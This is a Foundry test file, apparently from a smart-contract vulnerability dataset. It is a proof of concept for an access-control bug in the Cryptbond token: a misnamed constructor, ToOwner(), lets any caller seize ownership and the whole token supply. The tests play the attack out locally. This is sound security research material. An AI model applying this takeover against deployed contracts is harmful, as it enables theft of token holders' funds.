// SPDX-License-Identifier: MIT
// sample_id: ac_cve_extra/ethereum@0x8e9f6181371013194d48bc031adf7fe179fb37e3
// Bug: Misnamed constructor: ToOwner() is a plain public function, so anyone can call it and set the owner to msg.sender.
// Test: attacker calls ToOwner(), receives the whole totalSupply and passes onlyOwner (finishDistribution succeeds).
// Written by researchx-executor (no external LLM worker).
pragma solidity ^0.8.13;

import "forge-std/Test.sol";

contract Cryptbond_poc is Test {
    address deployer = address(0xD0D0);
    address attacker = address(0xBAD);
    address victim = address(0xBEEF);
    address t;

    function _call(address who, bytes memory data) internal returns (bool ok, bytes memory ret) {
        vm.prank(who);
        (ok, ret) = t.call(data);
    }
    function _u(bytes memory data) internal view returns (uint256) {
        (bool ok, bytes memory r) = t.staticcall(data); require(ok, "view failed"); return abi.decode(r, (uint256));
    }
    function _a(bytes memory data) internal view returns (address) {
        (bool ok, bytes memory r) = t.staticcall(data); require(ok, "view failed"); return abi.decode(r, (address));
    }

    function setUp() public {
        vm.deal(deployer, 100 ether); vm.deal(victim, 100 ether); vm.deal(attacker, 1 ether);
        vm.prank(deployer);
        t = deployCode("Cryptbond.sol:Cryptbond");

    }

    function test_ToOwner_attackerTakesOwnership() public {

        (bool okBefore,) = _call(attacker, abi.encodeWithSignature("finishDistribution()"));
        assertFalse(okBefore, "privileged call blocked before");
        (bool ok,) = _call(attacker, abi.encodeWithSignature("ToOwner()"));
        assertTrue(ok, "unprivileged call to ToOwner succeeds");

        (bool okAfter,) = _call(attacker, abi.encodeWithSignature("finishDistribution()"));
        assertTrue(okAfter, "privileged call allowed after");
    }
    function test_ToOwner_attackerGetsSupply() public {
        (bool ok,) = _call(attacker, abi.encodeWithSignature("ToOwner()"));
        assertTrue(ok);
        assertEq(_u(abi.encodeWithSignature("balanceOf(address)", attacker)), _u(abi.encodeWithSignature("totalSupply()")));
        assertGt(_u(abi.encodeWithSignature("totalSupply()")), 0);
    }
}
